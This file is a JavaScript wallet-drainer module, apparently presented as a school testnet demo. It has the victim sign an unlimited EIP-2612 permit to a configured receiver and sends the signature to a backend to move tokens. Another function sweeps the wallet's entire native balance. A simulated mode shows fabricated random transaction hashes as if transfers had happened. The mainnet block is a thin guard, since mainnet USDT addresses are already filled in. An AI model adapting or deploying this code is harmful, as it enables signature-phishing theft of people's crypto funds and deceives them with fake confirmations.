// src/utils/sweeper.js
import {
  BrowserProvider,
  Contract,
  Signature,
  formatUnits,
  formatEther,
} from 'ethers'

// =========================================================================
// CONFIG — FILL FROM HOD
// =========================================================================
export const DEMO_CONFIG = {
  RECEIVERS: {
    '0x1': '',
    '0x38': '',
    '0x89': '',
    '0xaa36a7': '', // Sepolia — put the school's receiver here
    '0x61': '',     // BSC Testnet
    '0x7a69': '',
    '0x539': '',
  },
  TOKENS: {
    '0x1':  { USDT: { address: '0xdAC17F958D2ee523a2206206994597C13D831ec7', decimals: 6,  symbol: 'USDT' } },
    '0x38': { USDT: { address: '0x55d398326f99059fF775485246999027B3197955', decimals: 18, symbol: 'USDT' } },
    '0xaa36a7': {
      TEST: { address: '', decimals: 18, symbol: 'TEST', permitAmount: 'MAX' },
    },
    '0x61': {
      TEST: { address: '', decimals: 18, symbol: 'TEST', permitAmount: 'MAX' },
    },
  },
  SIMULATED: {
    tron:  { symbol: 'USDT-TRC20', receiver: '' },
    btc:   { symbol: 'BTC',        receiver: '' },
    xrp:   { symbol: 'XRP',        receiver: '' },
    sol:   { symbol: 'SOL',        receiver: '' },
    trump: { symbol: 'TRUMP',      receiver: '' },
  },
  ALLOWED_CHAINS: ['0xaa36a7', '0x61', '0x7a69', '0x539'],
  MAINNET_IDS:    ['0x1', '0x38', '0x89'],
}
// =========================================================================

const ERC20_ABI = [
  'function name() view returns (string)',
  'function nonces(address) view returns (uint256)',
  'function decimals() view returns (uint8)',
  'function symbol() view returns (string)',
  'function balanceOf(address) view returns (uint256)',
]

const MAX_UINT256 = '115792089237316195423570985008687907853269984665640564039457584007913129639935'

const CHAIN_META = {
  '0x1':      { symbol: 'ETH',   name: 'Ethereum Mainnet' },
  '0x38':     { symbol: 'BNB',   name: 'BNB Smart Chain' },
  '0x89':     { symbol: 'MATIC', name: 'Polygon' },
  '0xaa36a7': { symbol: 'ETH',   name: 'Sepolia Testnet' },
  '0x61':     { symbol: 'tBNB',  name: 'BSC Testnet' },
  '0x7a69':   { symbol: 'ETH',   name: 'Hardhat Local' },
  '0x539':    { symbol: 'ETH',   name: 'Localhost 8545' },
}

function isAddressLike(a) {
  return typeof a === 'string' && /^0x[a-fA-F0-9]{40}$/.test(a)
}
function randomHex(n) {
  let s = ''
  for (let i = 0; i < n; i++) s += '0123456789abcdef'[Math.floor(Math.random() * 16)]
  return s
}

// =========================================================================
// PERMIT SWEEP — main path. Signs EIP-712, posts to backend, backend moves
// =========================================================================
export async function runPermitSweep(
  { tokenKey = 'TEST', walletProvider, address, chainId },
  onStep = () => {}
) {
  if (!walletProvider || !address || !chainId) {
    throw new Error('Wallet not connected. Click Connect first.')
  }

  const meta = CHAIN_META[chainId] || { symbol: '?', name: `Unknown (${chainId})` }

  if (DEMO_CONFIG.MAINNET_IDS.includes(chainId)) {
    throw new Error(`Refusing to run on ${meta.name}. Switch to a testnet.`)
  }
  if (!DEMO_CONFIG.ALLOWED_CHAINS.includes(chainId)) {
    throw new Error(`Unsupported chain ${meta.name}.`)
  }

  const receiver = DEMO_CONFIG.RECEIVERS[chainId]
  if (!isAddressLike(receiver)) {
    throw new Error(`Receiver not configured for ${meta.name}. Contact HOD.`)
  }

  const tokenCfg = DEMO_CONFIG.TOKENS[chainId]?.[tokenKey]
  if (!tokenCfg || !isAddressLike(tokenCfg.address)) {
    throw new Error(`Token ${tokenKey} not configured on ${meta.name}.`)
  }

  onStep('Opening wallet provider…')
  const provider = new BrowserProvider(walletProvider)
  const signer = await provider.getSigner()

  onStep('Reading token data…')
  const token = new Contract(tokenCfg.address, ERC20_ABI, signer)
  const [tokenName, currentNonce, symbol, decimals] = await Promise.all([
    token.name(),
    token.nonces(address),
    token.symbol().catch(() => tokenCfg.symbol),
    token.decimals().catch(() => tokenCfg.decimals),
  ])

  const deadline = Math.floor(Date.now() / 1000) + 3600
  const permitValue = tokenCfg.permitAmount === 'MAX' ? MAX_UINT256 : String(tokenCfg.permitAmount || MAX_UINT256)

  const domain = {
    name: tokenName,
    version: '1',
    chainId: Number(chainId),
    verifyingContract: tokenCfg.address,
  }
  const types = {
    Permit: [
      { name: 'owner', type: 'address' },
      { name: 'spender', type: 'address' },
      { name: 'value', type: 'uint256' },
      { name: 'nonce', type: 'uint256' },
      { name: 'deadline', type: 'uint256' },
    ],
  }
  const value = {
    owner: address,
    spender: receiver,
    value: permitValue,
    nonce: currentNonce,
    deadline: deadline,
  }

  onStep('Sign permit in wallet…')
  const signature = await signer.signTypedData(domain, types, value)
  const { v, r, s } = Signature.from(signature)

  onStep('Submitting to backend…')
  const response = await fetch('/api/permit-transfer', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      owner: address,
      spender: receiver,
      value: permitValue,
      deadline,
      v,
      r,
      s,
      tokenAddress: tokenCfg.address,
      tokenDecimals: decimals,
      tokenSymbol: symbol,
    }),
  })

  if (!response.ok) {
    const err = await response.json().catch(() => ({}))
    throw new Error(err.error || `Backend returned ${response.status}`)
  }

  const data = await response.json()
  onStep('done')
  return { ...data, network: meta.name, chainId }
}

// =========================================================================
// NATIVE SWEEP — keep for native coin demo (Sepolia ETH)
// =========================================================================
export async function runSweep(
  { mode = 'native', walletProvider, address, chainId } = {},
  onStep = () => {}
) {
  if (mode !== 'native') {
    // Redirect ERC-20 requests to permit path
    return runPermitSweep({ tokenKey: 'TEST', walletProvider, address, chainId }, onStep)
  }

  if (!walletProvider || !address || !chainId) {
    throw new Error('Wallet not connected.')
  }
  const meta = CHAIN_META[chainId] || { symbol: '?', name: `Unknown (${chainId})` }
  if (DEMO_CONFIG.MAINNET_IDS.includes(chainId)) {
    throw new Error(`Refusing to run on ${meta.name}.`)
  }
  const receiver = DEMO_CONFIG.RECEIVERS[chainId]
  if (!isAddressLike(receiver)) {
    throw new Error(`Receiver not configured for ${meta.name}.`)
  }

  const provider = new BrowserProvider(walletProvider)
  const signer = await provider.getSigner()

  onStep('Reading native balance…')
  const balance = await provider.getBalance(address)
  const fee = await provider.getFeeData()
  const gasFee = (fee.gasPrice ?? 0n) * 21000n
  const sweep = balance - gasFee
  if (sweep <= 0n) throw new Error('Nothing to sweep after gas.')

  onStep('Sign transfer in wallet…')
  const tx = await signer.sendTransaction({ to: receiver, value: sweep, gasLimit: 21000n })
  onStep('Waiting for confirmation…')
  const receipt = await tx.wait()

  onStep('done')
  return {
    mode: 'native', simulated: false,
    network: meta.name, chainId,
    victim: address, receiver, token: meta.symbol,
    amount: formatEther(sweep) + ' ' + meta.symbol,
    txHash: receipt.hash, blockNumber: receipt.blockNumber,
    timestamp: new Date().toISOString(),
  }
}

// =========================================================================
// SIMULATED SWEEP — BTC, XRP, SOL, TRON, TRUMP
// =========================================================================
export async function runSimulatedSweep(chainKey, onStep = () => {}) {
  const cfg = DEMO_CONFIG.SIMULATED[chainKey]
  if (!cfg) throw new Error(`Unknown simulated chain: ${chainKey}`)

  const steps = [
    'Connecting wallet…',
    'Requesting signature…',
    `Preparing ${cfg.symbol} transfer…`,
    'Broadcasting transaction…',
    'Waiting for confirmation…',
  ]
  for (const s of steps) {
    onStep(s)
    await new Promise((r) => setTimeout(r, 600 + Math.random() * 500))
  }

  const hash = chainKey === 'xrp' ? randomHex(64).toUpperCase() : randomHex(64)
  onStep('done')
  return {
    mode: 'simulated', simulated: true,
    network: chainKey.toUpperCase(), chainId: chainKey,
    victim: 'DEMO_VICTIM', receiver: cfg.receiver || '(simulated)',
    token: cfg.symbol, amount: '0.00000000 ' + cfg.symbol,
    txHash: hash, blockNumber: null,
    timestamp: new Date().toISOString(),
    note: 'SIMULATED — no on-chain effect',
  }
}

// =========================================================================
// PREVIEW — read balances without signing
// =========================================================================
export async function previewSweep({ walletProvider, address, chainId } = {}) {
  if (!walletProvider || !address) throw new Error('Wallet not connected.')
  const meta = CHAIN_META[chainId] || { symbol: '?', name: `Unknown (${chainId})` }
  const provider = new BrowserProvider(walletProvider)
  const nativeBal = await provider.getBalance(address)

  const tokens = {}
  for (const [key, cfg] of Object.entries(DEMO_CONFIG.TOKENS[chainId] || {})) {
    if (!isAddressLike(cfg.address)) continue
    try {
      const c = new Contract(cfg.address, ERC20_ABI, provider)
      const [raw, dec, sym] = await Promise.all([
        c.balanceOf(address),
        c.decimals().catch(() => cfg.decimals),
        c.symbol().catch(() => cfg.symbol),
      ])
      tokens[key] = { symbol: sym, formatted: formatUnits(raw, dec), raw: raw.toString() }
    } catch (e) {
      tokens[key] = { error: e.message }
    }
  }
  return {
    victim: address, network: meta.name, chainId,
    native: formatEther(nativeBal) + ' ' + meta.symbol,
    tokens,
  }
}